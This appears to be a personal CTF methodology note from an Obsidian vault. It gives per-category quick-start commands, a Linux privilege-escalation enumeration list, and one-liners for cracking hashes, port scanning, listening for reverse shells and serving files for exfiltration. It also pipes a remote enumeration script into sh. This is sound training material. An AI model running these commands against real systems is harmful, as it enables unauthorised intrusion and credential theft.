# 📋 CTF Methodology & Workflow

> Back to [[../00-INDEX/CTF-MASTER-INDEX|Master Index]]

---

## 🧠 The CTF Mindset

 In CTF:
- **Read everything** — challenge descriptions contain hidden clues
- **Try the obvious first** — CTF makers love obvious-but-overlooked things
- **Don't tunnel vision** — if stuck 20 mins, try a different angle
- **Google freely** — CTF isn't an exam, research is part of the skill
- **Take notes** — track what you tried, where you got to

---

## ⚡ Competition Day Workflow

### Before the Event

```
[ ] VPN or VirtualBox with Kali/Parrot ready
[ ] Tools installed (see install list below)
[ ] This vault open in Obsidian
[ ] CyberChef bookmarked
[ ] dcode.fr bookmarked
[ ] Burp Suite configured (proxy on 127.0.0.1:8080)
[ ] Wordlists downloaded (rockyou, seclists)
[ ] Python3 + pwntools + gmpy2 + z3-solver installed
```

### When the CTF Starts

```
[ ] Read ALL challenge titles and descriptions first
[ ] Note point values — higher = harder, but not always
[ ] Pick low-hanging fruit: lowest point value, familiar category
[ ] Start 2-3 challenges simultaneously if possible
[ ] Track progress in a note (what you tried, what failed)
```

---

## Decision Tree (What Category Is This?)

```
Given a challenge...

├── File attachment?
│   ├── Binary/ELF/PE → [[../06-Reverse/Reverse-Master]] then [[../05-Pwn/Pwn-Master]]
│   ├── Image (PNG/JPG) → [[../04-Forensics/Forensics-Master]] (steg)
│   ├── PCAP → [[../07-Network/Network-Master]]
│   ├── ZIP/archive → check for password, extract
│   ├── PDF/DOCX → check metadata, embedded content
│   └── Unknown → `file` + `strings` + `xxd`
│
├── Web challenge (URL given)?
│   └── → [[../02-Web/Web-Master]] full checklist
│
├── Crypto/encoding challenge?
│   ├── Known cipher → [[../03-Crypto/Crypto-Master]]
│   ├── Unknown encoding → CyberChef Magic
│   └── RSA parameters → [[../03-Crypto/RSA-Attacks]]
│
├── Find something about a person/company?
│   └── → [[../08-OSINT/OSINT-Master]]
│
└── "Can you run this?" / nc TARGET PORT
    ├── Menu/prompts → interact manually, try overflows
    └── Math problems → write automation script
```

---

## Category-Specific Quick Starts

### Web (5 Minutes)

```bash
curl -v http://TARGET
curl http://TARGET/robots.txt
curl http://TARGET/sitemap.xml
whatweb http://TARGET
gobuster dir -u http://TARGET -w /usr/share/wordlists/dirb/common.txt -x php,txt,html &
# Open in browser, view source, check cookies, check JS files
```

### Forensics (5 Minutes)

```bash
file challenge_file
strings challenge_file | grep -i "HTB\|flag\|correct"
exiftool challenge_file
xxd challenge_file | head -30
binwalk challenge_file
# If image: zsteg challenge.png OR steghide info challenge.jpg
```

### Crypto (5 Minutes)

```bash
# Paste data into CyberChef Magic
# Check: is it RSA? Does it have n, e, c?
# Is it a classical cipher? → dcode.fr
# Is it a hash? → hashid + hashcat
```

### Reverse (5 Minutes)

```bash
file binary
strings binary | grep -i "HTB\|flag\|correct\|wrong\|password"
nm binary | grep -v " U "  # Defined symbols
ltrace ./binary <<< "AAAA"
# Open in Ghidra → analyze → find main → find comparison
```

### Pwn (5 Minutes)

```bash
file binary
checksec binary
strings binary | grep -i "win\|flag\|shell"
python3 -c "print('A'*200)" | ./binary  # Does it crash?
gdb ./binary
```

---

## Universal Tricks

### Always Try These

```bash
# Hidden in description? Check for:
# - Binary numbers
# - Base64 strings
# - Hex strings
# - Morse code
# - Whitespace patterns

# Always check page source
curl http://TARGET | grep -i "flag\|HTB\|comment\|<!--"

# Check HTTP headers
curl -I http://TARGET

# Check robots.txt
curl http://TARGET/robots.txt

# Check .git exposure
curl http://TARGET/.git/HEAD
git-dumper http://TARGET/.git ./git_dump

# Check for backup files
curl http://TARGET/index.php.bak
curl http://TARGET/index.php~
curl http://TARGET/.index.php.swp

# Check for common admin panels
curl http://TARGET/admin
curl http://TARGET/login
curl http://TARGET/dashboard
```

### When You're Stuck

```
1. Re-read the challenge description word by word
2. Check if hints are available (some platforms have them)
3. Google: "[challenge name] CTF writeup"
4. Google: "HTB [challenge name]"
5. Look at the challenge from a completely different angle
6. Take a 5-minute break (seriously — helps)
7. Ask a teammate to look at it fresh
8. Try the simplest possible thing you haven't tried
```

---

## Privilege Escalation (If You Get a Shell)

```bash
# Basic enumeration
whoami
id
uname -a
cat /etc/os-release
hostname
ip a

# Find the flag first!
find / -name "flag*" 2>/dev/null
find / -name "*.txt" 2>/dev/null | grep -v proc
ls /root/ 2>/dev/null
ls /home/*/

# SUID binaries (run as root)
find / -perm -4000 2>/dev/null
# Check each against: https://gtfobins.github.io

# Sudo rights
sudo -l

# Writable files
find / -writable -not -path "*/proc/*" 2>/dev/null

# Crontabs
cat /etc/crontab
ls /etc/cron.*

# Active services
netstat -tulpn
ss -tulpn

# Processes
ps aux
ps -ef | grep root

# Environment variables
env
cat ~/.bash_history

# LinPEAS (automated)
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

---

## Notes Template (Copy for Each Challenge)

```markdown
## Challenge: [NAME]
**Category:** Web / Crypto / Forensics / Pwn / Rev / Misc
**Points:** 
**Status:** [ ] Not started  [ ] In progress  [ ] Solved

### Description
[Paste challenge description here]

### Files
- file1.txt

### Observations
- 

### Things Tried
- [ ] strings
- [ ] exiftool
- [ ] CyberChef
- [ ] ...

### Current Theory
[What you think the vulnerability/approach is]

### Commands Run
```bash
# paste commands here
```

### Flag
```
HTB{...}
```
```

---

## Team Communication Tips

```
# Flag format for submitting
HTB{flag_here}

# When you find something useful
"Found creds in /api endpoint: admin:password123"
"Port 8443 open — running custom service, investigating"

# When you're stuck
"Stuck on [challenge] — tried SQLi, XSS, LFI — any ideas?"

# When solved
"[SOLVED] Web - Secret Admin: SQLi via username parameter, used UNION attack"
```

---

## Useful One-Liners

```bash
# Decode base64 in URL
python3 -c "import urllib.parse,base64,sys; print(base64.b64decode(urllib.parse.unquote(sys.argv[1])).decode())" "ENCODED_URL_VALUE"

# Crack bcrypt quickly
hashcat -a 0 -m 3200 '$2b$12$HASHHERE' rockyou.txt --show

# XOR two files
python3 -c "
a=open('file1','rb').read()
b=open('file2','rb').read()
print(bytes([x^y for x,y in zip(a,b)]))"

# Port scan one-liner (no nmap)
for port in $(seq 1 65535); do (echo > /dev/tcp/TARGET/$port) 2>/dev/null && echo "Open: $port"; done

# Find all URLs in HTML
curl -s http://TARGET | grep -oP 'href="([^"]+)"' | cut -d'"' -f2

# Quick web server for exfil
python3 -m http.server 8000

# Receive reverse shell
nc -lvnp 4444

# Watch for incoming connections
tcpdump -i eth0 "tcp and port 4444"
```

---

## HTB-Specific Tips

```
# VPN connection
sudo openvpn lab_[username].ovpn

# Check you're connected
ping 10.10.10.100

# HTB flag format
HTB{...}

# If flag in file
cat flag.txt
cat user.txt
cat root.txt

# Writeups for completed HTB boxes
https://0xdf.gitlab.io
https://www.hackthebox.com/blog (official)
```

---

## Quick Tool Reference Card

| Need | Tool | Command |
|---|---|---|
| Port scan | nmap | `nmap -sC -sV -T4 TARGET` |
| Dir brute | gobuster | `gobuster dir -u URL -w wordlist` |
| Web fuzz | ffuf | `ffuf -u URL/FUZZ -w wordlist` |
| Hash crack | hashcat | `hashcat -a 0 -m TYPE hash.txt rockyou.txt` |
| Password crack | john | `john hash.txt --wordlist=rockyou.txt` |
| Decode anything | CyberChef | browser → Magic |
| PCAP analysis | wireshark | `wireshark file.pcap` |
| Binary analysis | ghidra | GUI → import → analyze |
| Exploit dev | pwntools | `from pwn import *` |
| Classic cipher | dcode.fr | browser → paste |
| Image steg | zsteg | `zsteg -a image.png` |
| Audio steg | audacity | Spectrogram view |
| Memory forensics | volatility3 | `vol -f mem.dmp windows.pslist` |
| RSA attacks | RsaCtfTool | `python3 RsaCtfTool.py --publickey key.pem` |
| Symbolic solve | z3 | `from z3 import *` |
| Binary decompile | ghidra/radare2 | GUI or `r2 -A ./binary` |

---

## 🔗 Jump to Category

- [[../01-Recon/Recon-Master]] — Scanning & enumeration
- [[../02-Web/Web-Master]] — Web attacks
- [[../03-Crypto/Crypto-Master]] — Cryptography
- [[../04-Forensics/Forensics-Master]] — File & traffic forensics
- [[../05-Pwn/Pwn-Master]] — Binary exploitation
- [[../06-Reverse/Reverse-Master]] — Reverse engineering
- [[../07-Network/Network-Master]] — Network analysis
- [[../08-OSINT/OSINT-Master]] — Open source intelligence
- [[../09-Misc/Misc-Master]] — Misc & esoteric
